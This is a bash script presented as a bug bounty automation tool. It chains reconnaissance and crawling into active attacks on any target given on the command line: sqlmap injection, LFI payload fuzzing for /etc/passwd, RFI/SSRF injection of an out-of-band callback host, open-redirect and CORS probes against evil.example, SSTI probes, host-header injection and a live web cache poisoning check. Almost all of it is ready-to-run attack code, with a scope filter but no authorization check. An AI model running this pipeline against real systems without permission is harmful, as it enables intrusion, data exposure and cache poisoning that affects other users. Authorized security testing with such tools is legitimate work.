#!/bin/bash
# master_hunt.sh v2.0 — Master Bug Bounty Hunter (advanced spider + active vuln testing)
# @VangduSec
# Usage: master_hunt <domain|ip[:port]>   (SCOPE='regex' BLIND_XSS='url' COLLAB='oob' optional)
#
# v2 over v1:
#   spider   : katana(headless)+hakrawler+gospider+gau+wayback deep crawl
#   params   : active discovery (arjun + x8 + paramspider) + crawled, uro-deduped, gf-categorised
#   testing  : XSS(dalfox), SQLi(nuclei-dast+sqlmap), LFI(ffuf+payloads), RFI, open-redirect,
#              SSRF/SSTI(nuclei), GraphQL introspection, CORS, 403 bypass, HTTP methods, IDOR
#   JS       : delegates to SecretCrawler v3 deep engine (no duplication)
#   fixes    : uro dedup, alive-filter before testing, rate limits, portable paths, payload set

set -o pipefail
export PATH="$PATH:/usr/local/bin:/usr/local/go/bin:$HOME/go/bin:/root/go/bin:$HOME/.local/bin"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# ── Config (env-overridable) ─────────────────────────────────────────────────
THREADS="${THREADS:-50}"; RATELIMIT="${RATELIMIT:-150}"; CRAWL_DEPTH="${CRAWL_DEPTH:-3}"
SCOPE_REGEX="${SCOPE:-}"; EXCLUDE_REGEX="${EXCLUDE:-}"
BLIND_XSS="${BLIND_XSS:-}"                       # dalfox blind callback
COLLAB="${COLLAB:-}"                             # OOB host for RFI/SSRF (interactsh)
PARALLEL="${PARALLEL:-1}"
PAYLOADS="${PAYLOADS:-$SCRIPT_DIR/payloads}"
JSRECON_DEEP="${JSRECON_DEEP:-$HOME/VangduScripts/js-recon/jsrecon_deep.py}"
TOOLS_DIR="${TOOLS_DIR:-$HOME/tools}"
NUCLEI_TEMPLATES="${NUCLEI_TEMPLATES:-$HOME/nuclei-templates}"; [ -d "$NUCLEI_TEMPLATES" ] || NUCLEI_TEMPLATES="/root/nuclei-templates"

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'
info(){ echo -e "${GREEN}[+]${NC} $1"; }; warn(){ echo -e "${YELLOW}[!]${NC} $1"; }
section(){ echo -e "\n${CYAN}${BOLD}━━━ $1 ━━━${NC}"; }
have(){ command -v "$1" >/dev/null 2>&1; }
high(){ echo -e "${RED}${BOLD}[HIGH]${NC} $1"; echo "[HIGH] $1" >> final_report.txt; }
medium(){ echo -e "${YELLOW}${BOLD}[MEDIUM]${NC} $1"; echo "[MEDIUM] $1" >> final_report.txt; }
low(){ echo -e "${GREEN}[LOW]${NC} $1"; echo "[LOW] $1" >> final_report.txt; }

CHECKPOINT=".checkpoint"
phase_skip(){ grep -qx "$1" "$CHECKPOINT" 2>/dev/null; }
run_phase(){ local n="$1"; shift; phase_skip "$n" && { warn "skip [$n]"; return 0; }; "$@"; echo "$n" >> "$CHECKPOINT"; }
scope_filter(){ if [ -n "$SCOPE_REGEX" ]; then grep -Ei "$SCOPE_REGEX"; else cat; fi | { if [ -n "$EXCLUDE_REGEX" ]; then grep -Eiv "$EXCLUDE_REGEX"; else cat; fi; }; }

# ── Input ────────────────────────────────────────────────────────────────────
[ $# -eq 0 ] && { echo "Usage: $0 <domain|ip[:port]>"; exit 1; }
RAW="$1"; RAW="${RAW#http://}"; RAW="${RAW#https://}"; RAW="${RAW%/}"
IS_DOMAIN=true; PORT=""
if [[ "$RAW" =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}(:[0-9]+)?$ ]]; then IS_DOMAIN=false; TARGET="${RAW%%:*}"; [[ "$RAW" == *:* ]] && PORT="${RAW##*:}"; BASE_URL="http://$RAW"
else TARGET="$RAW"; ROOT="${TARGET#www.}"; BASE_URL="https://$TARGET"; [ -z "$SCOPE_REGEX" ] && SCOPE_REGEX="$(echo "$ROOT" | sed 's/\./\\./g')"; fi
OUTDIR="${TARGET//:/_}_hunt_$(date +%Y%m%d_%H%M)"; mkdir -p "$OUTDIR" && cd "$OUTDIR" || exit 1

clear; echo -e "${RED}${BOLD}"
cat << 'EOF'
  __  __ ___  ___ _____ ___ ___   _  _ _   _ _  _ _____
 |  \/  | _ \/ __|_   _| __| _ \ | || | | | | \| |_   _|
 | |\/| |   /\__ \ | | | _||   / | __ | |_| | .` | | |    v2
 |_|  |_|_|_\|___/ |_| |___|_|_\ |_||_|\___/|_|\_| |_|
EOF
echo -e "${NC}  ${BOLD}Master Hunter v2 | spider+active | @VangduSec${NC}"
echo -e "  ${YELLOW}Target${NC}:${CYAN}$RAW${NC}  ${YELLOW}Scope${NC}:${CYAN}${SCOPE_REGEX:-<any>}${NC}  ${YELLOW}Out${NC}:${CYAN}$(pwd)${NC}\n"
: > final_report.txt; { echo "=== MASTER HUNT v2 ==="; echo "Target: $TARGET  Date: $(date)"; } >> final_report.txt
[ -d "$PAYLOADS" ] || warn "payload dir missing ($PAYLOADS) — LFI/RFI fuzzing will be limited"

# ═══════════════ PHASE 1: RECON (subdomains -> live) ═══════════════
p_recon(){
  section "01. SUBDOMAIN ENUM"
  if [ "$IS_DOMAIN" = true ]; then
    have subfinder   && subfinder -d "$ROOT" -all -recursive -silent 2>/dev/null | anew -q subs.txt
    have assetfinder && assetfinder --subs-only "$ROOT" 2>/dev/null | anew -q subs.txt
    have findomain   && findomain -t "$ROOT" -q 2>/dev/null | anew -q subs.txt
    have amass       && timeout 30 amass enum -passive -d "$ROOT" -silent 2>/dev/null | anew -q subs.txt
    scope_filter < subs.txt | sort -u -o subs.txt
    # permutations
    n=$(wc -l < subs.txt); if [ "${n:-0}" -gt 0 ] && [ "${n:-0}" -le 400 ]; then
      { have dnsgen && dnsgen subs.txt 2>/dev/null; have alterx && alterx -l subs.txt -silent 2>/dev/null; } | sort -u | head -200000 > perms.txt
    fi
    cat subs.txt perms.txt 2>/dev/null | sort -u > subs_all.txt
    have dnsx && dnsx -l subs_all.txt -silent 2>/dev/null | scope_filter | sort -u > subs_res.txt || cp subs.txt subs_res.txt
    [ -s subs_res.txt ] || cp subs.txt subs_res.txt
    cat subs_res.txt | httpx -silent -threads "$THREADS" -rl "$RATELIMIT" 2>/dev/null | scope_filter | anew -q alive.txt
  else echo "$BASE_URL" > alive.txt; echo "$TARGET" > subs.txt; cp subs.txt subs_res.txt; fi
  info "subdomains:$(wc -l < subs.txt 2>/dev/null) alive:$(wc -l < alive.txt 2>/dev/null)"
}

# ═══════════════ PHASE 2: ADVANCED SPIDER (deep crawl) ═══════════════
p_spider(){
  section "02. ★ ADVANCED SPIDER (deep crawl) ★"
  have katana    && { info "katana (headless -jc)"; cat alive.txt | katana -d "$CRAWL_DEPTH" -jc -kf all -headless -no-sandbox -c 30 -silent 2>/dev/null | anew -q urls.txt; }
  have hakrawler && { info "hakrawler";  cat alive.txt | hakrawler -d "$CRAWL_DEPTH" -subs 2>/dev/null | anew -q urls.txt; }
  have gospider  && { info "gospider";   gospider -S alive.txt -d "$CRAWL_DEPTH" -c 10 -t 20 --js -q 2>/dev/null | grep -oE 'https?://[^ ]+' | anew -q urls.txt; }
  [ "$IS_DOMAIN" = true ] && have gau && { info "gau";        cat subs.txt | gau --threads 5 2>/dev/null | anew -q urls.txt; }
  [ "$IS_DOMAIN" = true ] && have waybackurls && { info "wayback"; cat subs.txt | waybackurls 2>/dev/null | anew -q urls.txt; }
  scope_filter < urls.txt | sort -u -o urls.txt
  info "URLs crawled: $(wc -l < urls.txt 2>/dev/null)"
  # categorize surface
  grep -iE "/api/|/v[0-9]/|/rest/|/graphql" urls.txt 2>/dev/null | sort -u > api_endpoints.txt
  grep -iE "login|auth|token|password|reset|oauth|sso|saml" urls.txt 2>/dev/null | sort -u > auth_urls.txt
  grep -iE "admin|dashboard|manage|panel|config|debug|internal" urls.txt 2>/dev/null | sort -u > admin_urls.txt
}

# ═══════════════ PHASE 3: PARAM DISCOVERY + PIPELINE ═══════════════
p_params(){
  section "03. PARAM DISCOVERY + PIPELINE"
  grep "=" urls.txt 2>/dev/null | grep -iEv "\.(png|jpe?g|gif|svg|css|woff2?|ico|ttf)(\?|$)" > params_crawled.txt
  # ACTIVE discovery on live hosts (finds hidden params crawl missed)
  if have arjun; then info "arjun (active param discovery)"; arjun -i alive.txt -oT params_arjun.txt -q 2>/dev/null; fi
  if have x8 && [ -f "$PAYLOADS/params.txt" ]; then info "x8 (param bruteforce)";
    head -30 alive.txt | while read -r u; do x8 -u "$u" -w "$PAYLOADS/params.txt" -O url 2>/dev/null; done | grep -oE 'https?://[^ ]+' >> params_x8.txt; fi
  have paramspider && { info "paramspider"; awk -F/ '{print $3}' alive.txt | sort -u | while read -r d; do paramspider -d "$d" 2>/dev/null; done; find . -path "*results*" -name "*.txt" -exec cat {} \; 2>/dev/null >> params_pspider.txt; }
  cat params_crawled.txt params_arjun.txt params_x8.txt params_pspider.txt 2>/dev/null | sort -u > params_raw.txt
  # dedup (uro) + alive-filter
  if have uro; then uro -i params_raw.txt 2>/dev/null > params.txt; else sort -u params_raw.txt > params.txt; fi
  have httpx && cat params.txt | httpx -silent -mc 200,301,302,401,403 -rl "$RATELIMIT" 2>/dev/null | sort -u > params_live.txt || cp params.txt params_live.txt
  info "live param-URLs: $(wc -l < params_live.txt 2>/dev/null)"
  # gf categorize
  if have gf; then for c in xss sqli ssrf lfi redirect ssti idor; do gf "$c" < params_live.txt 2>/dev/null | sort -u > "gf_${c}.txt"; done; fi
  # smart fallback categories (numeric->sqli/idor, string->xss) when gf empty
  [ -s gf_sqli.txt ] || grep -iE "[?&](id|uid|user|item|product|order|cat|page|pid|num|ref|key)=[0-9]" params_live.txt 2>/dev/null | sort -u > gf_sqli.txt
  [ -s gf_xss.txt ]  || grep -iE "[?&](q|search|s|query|name|msg|text|redirect|url|next|return)=" params_live.txt 2>/dev/null | sort -u > gf_xss.txt
  [ -s gf_lfi.txt ]  || grep -iE "[?&](file|path|page|doc|include|template|load|read|dir|download)=" params_live.txt 2>/dev/null | sort -u > gf_lfi.txt
}

# ═══════════════ PHASE 4: JS RECON (delegate to v3 deep engine) ═══════════════
p_js(){
  section "04. JS RECON (deep engine)"
  cat alive.txt | { have getJS && getJS --complete 2>/dev/null; cat; } 2>/dev/null | grep -oE 'https?://[^ ]+\.js' >> js_urls.txt
  grep -iE "\.js(\?|$)" urls.txt 2>/dev/null >> js_urls.txt
  have subjs && cat alive.txt | subjs 2>/dev/null >> js_urls.txt
  scope_filter < js_urls.txt | sort -u | httpx -silent -mc 200 -rl "$RATELIMIT" 2>/dev/null | sort -u > live_js.txt
  info "live JS: $(wc -l < live_js.txt 2>/dev/null)"
  if [ -f "$JSRECON_DEEP" ] && [ -s live_js.txt ]; then
    mkdir -p deep; python3 "$JSRECON_DEEP" --js-list live_js.txt --outdir deep --scope "$SCOPE_REGEX" --insecure --max 150 2>/dev/null
    [ -s deep/secrets.jsonl ] && { c=$(wc -l < deep/secrets.jsonl); high "JS secrets: $c (deep/secrets.jsonl)"; }
    [ -s deep/endpoints.txt ] && cat deep/endpoints.txt >> api_endpoints.txt && sort -u api_endpoints.txt -o api_endpoints.txt
  fi
}

# ═══════════════ PHASE 5: VULN TESTING ═══════════════
p_xss(){ section "05. XSS (reflection-first)"; local s="gf_xss.txt"; [ -s "$s" ] || s="params_live.txt"; [ -s "$s" ] || return 0
  # reflection-first: kxss/Gxss find params whose value is reflected -> only fuzz those
  if have Gxss; then info "Gxss reflection scan"; cat "$s" | Gxss 2>/dev/null | grep -iE "reflection|vulnerable" | grep -oE 'https?://[^ ]+' | sort -u > xss_reflected.txt; fi
  if have kxss && [ ! -s xss_reflected.txt ]; then info "kxss reflection scan"; cat "$s" | kxss 2>/dev/null | grep -oE 'https?://[^ ]+' | sort -u > xss_reflected.txt; fi
  [ -s xss_reflected.txt ] && { medium "Reflected params ($(wc -l < xss_reflected.txt)): xss_reflected.txt"; s="xss_reflected.txt"; }
  have dalfox || return 0
  if [ -n "$BLIND_XSS" ]; then cat "$s" | dalfox pipe -b "$BLIND_XSS" --silence --no-spinner 2>/dev/null > xss.txt
  else cat "$s" | dalfox pipe --silence --no-spinner 2>/dev/null > xss.txt; fi
  [ -s xss.txt ] && high "XSS (dalfox): xss.txt"; }

p_sqli(){ section "06. SQLi"; local s="gf_sqli.txt"; [ -s "$s" ] || return 0
  have nuclei && cat params_live.txt | nuclei -dast -tags sqli -rl "$RATELIMIT" -c 20 -silent -o sqli_nuclei.txt 2>/dev/null
  [ -s sqli_nuclei.txt ] && high "SQLi (nuclei): sqli_nuclei.txt"
  if [ -f "$TOOLS_DIR/sqlmap/sqlmap.py" ] || have sqlmap; then
    local SM; SM=$(command -v sqlmap || echo "python3 $TOOLS_DIR/sqlmap/sqlmap.py")
    info "sqlmap on top 15 sqli candidates"; head -15 "$s" | while read -r u; do $SM -u "$u" --batch --level=2 --risk=2 --output-dir=sqlmap_out -q 2>/dev/null; done
    grep -rlqiE "is vulnerable|parameter.*injectable" sqlmap_out 2>/dev/null && high "SQLi (sqlmap): sqlmap_out/"
  fi; }

p_lfi(){ section "07. LFI (payload fuzzing)"; local s="gf_lfi.txt"; [ -s "$s" ] || return 0
  have nuclei && cat params_live.txt | nuclei -dast -tags lfi,fileupload -rl "$RATELIMIT" -c 20 -silent -o lfi_nuclei.txt 2>/dev/null
  [ -s lfi_nuclei.txt ] && high "LFI (nuclei): lfi_nuclei.txt"
  # ffuf payload fuzzing: replace param value with FUZZ, match /etc/passwd or win.ini signature
  if have ffuf && have qsreplace && [ -f "$PAYLOADS/lfi.txt" ]; then
    info "ffuf LFI payloads on $(wc -l < "$s") candidates"
    head -25 "$s" | qsreplace "FUZZ" | while read -r u; do
      ffuf -u "$u" -w "$PAYLOADS/lfi.txt" -mr "root:.*:0:0:|\[boot loader\]|\[fonts\]" -s -t 20 -rate "$RATELIMIT" 2>/dev/null | while read -r hit; do
        high "LFI CONFIRMED: $u (payload: $hit)"; echo "$u :: $hit" >> lfi_confirmed.txt; done
    done
  fi; }

p_rfi(){ section "08. RFI / SSRF"
  have nuclei && cat params_live.txt | nuclei -dast -tags ssrf,rfi -rl "$RATELIMIT" -c 20 -silent -o ssrf_nuclei.txt 2>/dev/null
  [ -s ssrf_nuclei.txt ] && high "SSRF/RFI (nuclei): ssrf_nuclei.txt"
  # RFI: inject OOB URL into file/include params, look for inclusion or callback
  if [ -n "$COLLAB" ] && have qsreplace; then
    info "RFI OOB injection -> $COLLAB"
    { [ -s gf_lfi.txt ] && cat gf_lfi.txt; [ -s gf_ssrf.txt ] && cat gf_ssrf.txt; } | qsreplace "http://$COLLAB/rfi" | head -40 | while read -r u; do curl -sk -m 6 "$u" >/dev/null 2>&1; done
    warn "check your interactsh/$COLLAB for RFI/SSRF callbacks"
  fi; }

p_redirect(){ section "09. OPEN REDIRECT"; local s="gf_redirect.txt"; [ -s "$s" ] || return 0; have qsreplace || return 0
  cat "$s" | qsreplace "https://evil.example" | head -60 | while read -r u; do
    loc=$(curl -sk -m 6 -o /dev/null -w '%{redirect_url}' "$u" 2>/dev/null)
    echo "$loc" | grep -qE "^https?://evil\.example" && { high "OPEN REDIRECT: $u"; echo "$u" >> redirect_confirmed.txt; }
  done; }

p_graphql(){ section "10. GRAPHQL INTROSPECTION"
  for p in /graphql /gql /api/graphql /v1/graphql /graphiql /playground /api/v1/graphql /query; do
    st=$(curl -sk -o /dev/null -w "%{http_code}" "${BASE_URL}${p}" -m 5 2>/dev/null)
    [[ "$st" =~ ^(200|400|405)$ ]] || continue
    resp=$(curl -sk -X POST "${BASE_URL}${p}" -H "Content-Type: application/json" -d '{"query":"{__schema{types{name}}}"}' -m 8 2>/dev/null)
    echo "$resp" | grep -q "__schema" && { high "GraphQL introspection ENABLED: ${BASE_URL}${p}"; echo "$resp" > graphql_schema_${p//\//_}.json; }
  done; }

p_cors(){ section "11. CORS"; [ -f "$TOOLS_DIR/corsy/corsy.py" ] && { python3 "$TOOLS_DIR/corsy/corsy.py" -i alive.txt -t 10 2>/dev/null > cors.txt; grep -qiE "vulnerable|reflected" cors.txt && high "CORS misconfig: cors.txt"; }
  # inline reflection check as fallback
  while read -r u; do
    acao=$(curl -sk -m 6 -H "Origin: https://evil.example" -o /dev/null -w '%{header_json}' "$u" 2>/dev/null | grep -io "evil.example")
    [ -n "$acao" ] && { medium "CORS origin reflected: $u"; echo "$u" >> cors_reflected.txt; }
  done < <(head -30 alive.txt); }

p_takeover(){ section "12. SUBDOMAIN TAKEOVER"
  have subzy && subzy run --targets subs.txt --hide-fails 2>/dev/null > takeover.txt
  have nuclei && [ -d "$NUCLEI_TEMPLATES/http/takeovers/" ] && cat subs.txt | nuclei -t "$NUCLEI_TEMPLATES/http/takeovers/" -rl "$RATELIMIT" -c 30 -silent 2>/dev/null >> takeover.txt
  [ -s takeover.txt ] && high "Subdomain takeover: takeover.txt"; }

p_bypass(){ section "13. 403 BYPASS + HTTP METHODS"
  while read -r u; do
    for h in X-Original-URL X-Rewrite-URL X-Forwarded-For X-Custom-IP-Authorization X-Host; do
      [ "$(curl -sk -o /dev/null -w '%{http_code}' -H "$h: 127.0.0.1" "$u" -m 5 2>/dev/null)" = "200" ] && { medium "403 bypass via $h: $u"; echo "$h $u" >> bypass403.txt; }
    done
  done < <(cat alive.txt | httpx -silent -mc 403 2>/dev/null | head -20)
  while read -r u; do for m in PUT DELETE PATCH; do
    st=$(curl -sk -o /dev/null -w '%{http_code}' -X "$m" "$u" -m 5 2>/dev/null); [[ "$st" =~ ^20(0|1)$ ]] && { medium "$m allowed: $u ($st)"; echo "$m $u" >> http_methods.txt; }
  done; done < <(head -20 api_endpoints.txt 2>/dev/null); }

p_idor(){ section "14. IDOR CANDIDATES"
  grep -oE "[?&][a-z_]*(id|user_id|account|profile|order|doc|file|uuid)[^&]*=[0-9]+" params_live.txt 2>/dev/null | sort -u > idor_candidates.txt
  [ -s idor_candidates.txt ] && medium "IDOR candidates ($(wc -l < idor_candidates.txt)) — test with 2 accounts: idor_candidates.txt"
  cat admin_urls.txt 2>/dev/null | httpx -silent -mc 200,401,403 -title 2>/dev/null > admin_live.txt
  [ -s admin_live.txt ] && medium "admin/sensitive panels: admin_live.txt"; }

# ── comprehensive DAST fuzzing (nuclei -dast auto-uses interactsh for BLIND/OOB) ──
p_dast(){ section "15. NUCLEI DAST (all fuzzing + OOB via interactsh)"; [ -s params_live.txt ] || return 0; have nuclei || return 0
  info "nuclei -dast (xss/sqli/lfi/ssrf/ssti/crlf/redirect/cmdi/prototype) — blind bugs confirmed via interactsh"
  cat params_live.txt | nuclei -dast -rl "$RATELIMIT" -c 25 -silent -o dast_all.txt 2>/dev/null
  [ -s dast_all.txt ] && { grep -iE "critical|high" dast_all.txt | while read -r l; do high "DAST: $l"; done; grep -i "medium" dast_all.txt | while read -r l; do medium "DAST: $l"; done; }; }

p_crlf(){ section "16. CRLF INJECTION"; [ -s params_live.txt ] || return 0; have crlfuzz || return 0
  info "crlfuzz"; crlfuzz -l params_live.txt -s -o crlf.txt 2>/dev/null
  [ -s crlf.txt ] && high "CRLF injection: crlf.txt"; }

p_ssti(){ section "17. SSTI (math-probe)"; [ -s params_live.txt ] || return 0; have qsreplace || return 0
  # inject engine-agnostic math; if 1339 (49*... ) style eval appears -> template injection
  cat params_live.txt | qsreplace 'aaa${{7*191}}bbb' | head -50 | while read -r u; do
    curl -sk -m 6 "$u" 2>/dev/null | grep -q "aaa1337bbb" && { high "SSTI CONFIRMED (\${{7*191}}=1337): $u"; echo "$u" >> ssti_confirmed.txt; }
  done
  cat params_live.txt | qsreplace 'aaa{{7*191}}bbb' | head -50 | while read -r u; do
    curl -sk -m 6 "$u" 2>/dev/null | grep -q "aaa1337bbb" && { high "SSTI CONFIRMED ({{7*191}}=1337): $u"; echo "$u" >> ssti_confirmed.txt; }
  done; }

p_hosthdr(){ section "18. HOST HEADER INJECTION"
  local m="hh$(date +%s).evil.example"
  while read -r u; do
    body=$(curl -sk -m 6 -H "X-Forwarded-Host: $m" -H "Host: $(echo "$u"|sed -E 's#https?://##;s#/.*##')" "$u" 2>/dev/null)
    echo "$body" | grep -q "$m" && { high "Host-header (X-Forwarded-Host) reflected: $u"; echo "$u" >> hostheader.txt; }
  done < <(head -25 alive.txt); }

p_cache(){ section "19. WEB CACHE POISONING (unkeyed header)"
  local m="cp$(date +%s).evil.example"
  while read -r u; do
    r1=$(curl -sk -m 6 -H "X-Forwarded-Host: $m" "$u" 2>/dev/null)
    echo "$r1" | grep -q "$m" || continue
    # confirm it sticks in cache for a normal request
    sleep 1; r2=$(curl -sk -m 6 "$u" 2>/dev/null)
    echo "$r2" | grep -q "$m" && { high "CACHE POISONING (X-Forwarded-Host persists unkeyed): $u"; echo "$u" >> cache_poison.txt; }
  done < <(head -20 alive.txt); }

p_cloud(){ section "20. CLOUD / S3 BUCKETS"; [ "$IS_DOMAIN" = true ] || return 0
  have s3scanner && { info "s3scanner"; s3scanner scan -bucket "$ROOT" 2>/dev/null | grep -iv "not_exist" > s3_buckets.txt; s3scanner scan -bucket "${ROOT%%.*}" 2>/dev/null | grep -iv "not_exist" >> s3_buckets.txt; }
  have cloud_enum && cloud_enum -k "$ROOT" --disable-azure --disable-gcp -qs 2>/dev/null >> s3_buckets.txt
  grep -iE "open|public|AuthenticatedRead|read" s3_buckets.txt 2>/dev/null && high "Public cloud bucket: s3_buckets.txt"; }

p_nuclei(){ section "21. FULL NUCLEI"; have nuclei && cat alive.txt | nuclei -severity critical,high,medium -rl "$RATELIMIT" -c 50 -silent -o nuclei_full.txt 2>/dev/null
  [ -s nuclei_full.txt ] && { grep -iE "critical|high" nuclei_full.txt | while read -r l; do high "$l"; done; grep -i "medium" nuclei_full.txt | while read -r l; do medium "$l"; done; }; }

# ── run order ────────────────────────────────────────────────────────────────
run_phase recon    p_recon
[ -s alive.txt ] || { warn "no live hosts; exit"; exit 1; }
run_phase spider   p_spider
run_phase params   p_params
run_phase js       p_js
# active tests — parallel where safe
if [ "$PARALLEL" = "1" ]; then
  run_phase xss p_xss & run_phase redirect p_redirect & run_phase graphql p_graphql & run_phase takeover p_takeover & wait
  run_phase sqli p_sqli & run_phase lfi p_lfi & run_phase rfi p_rfi & run_phase ssti p_ssti & wait
  run_phase dast p_dast & run_phase crlf p_crlf & wait
  run_phase hosthdr p_hosthdr & run_phase cache p_cache & run_phase cloud p_cloud & wait
  run_phase cors p_cors & run_phase bypass p_bypass & run_phase idor p_idor & wait
else
  for f in xss redirect graphql takeover sqli lfi rfi ssti dast crlf hosthdr cache cloud cors bypass idor; do run_phase "$f" "p_$f"; done
fi
run_phase nuclei p_nuclei

# ── final report ─────────────────────────────────────────────────────────────
section "FINAL REPORT"
H=$(grep -c "^\[HIGH\]" final_report.txt 2>/dev/null); M=$(grep -c "^\[MEDIUM\]" final_report.txt 2>/dev/null)
echo -e "\n  ${RED}${BOLD}HIGH (report these):${NC}"; grep "^\[HIGH\]" final_report.txt 2>/dev/null | sed 's/^\[HIGH\] /    ▶ /'
echo -e "\n  ${YELLOW}${BOLD}MEDIUM (verify):${NC}"; grep "^\[MEDIUM\]" final_report.txt 2>/dev/null | sed 's/^\[MEDIUM\] /    ▶ /'
echo -e "\n  Total: ${RED}${H:-0} HIGH${NC} | ${YELLOW}${M:-0} MEDIUM${NC}   Out: ${CYAN}$(pwd)${NC}"
have notify && [ "${H:-0}" -gt 0 ] && grep "^\[HIGH\]" final_report.txt | notify -silent 2>/dev/null
echo -e "\n  ${GREEN}${BOLD}Happy Hunting! — @VangduSec${NC}\n"
